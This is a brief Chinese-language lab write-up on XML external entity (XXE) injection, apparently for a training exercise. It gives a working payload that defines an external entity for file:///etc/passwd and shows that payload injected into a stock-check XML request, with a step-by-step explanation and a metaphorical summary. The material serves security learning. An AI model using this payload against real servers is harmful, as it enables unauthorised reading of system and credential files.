#XML external entity (XXE) injection【允许自定义实体，可以访问外部资源】
##关卡一：Exploiting XXE using external entities to retrieve files
**目标**：注入一个 XML 外部实体，读取 `/etc/passwd` 文件的内容。
**攻击payload**:<!DOCTYPE test [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
**原理**：1.抓包找到这样的XML格式
<?xml version="1.0" encoding="UTF-8"?>
<stockCheck>
    <productId>1</productId>
    <storeId>1</storeId>
</stockCheck>
          2.将payload写进去：
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE test [
<!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<stockCheck>
    <productId>&xxe;</productId>
    <storeId>1</storeId>
</stockCheck>
        3.DOCTYPE:强制插入规则；ENTITY xxe：定义变量名字叫xxe；SYSTEM：变量值在system；地址为"file:///etc/passwd"
        4.<productId>&xxe;</productId>放到这里
##总结：在别人的地盘（服务器），强行撑开领域（注入DTD，<!DOCTYPE test []>），在领域里制定我的规则（定义<!ENTITY xxe SYSTEM "file:///etc/passwd"> ），
领域覆盖了它原本的地盘，接管了他的人民，规定必须遵循我的规则，洗脑听我的命令（ <productId>&xxe;</productId>）
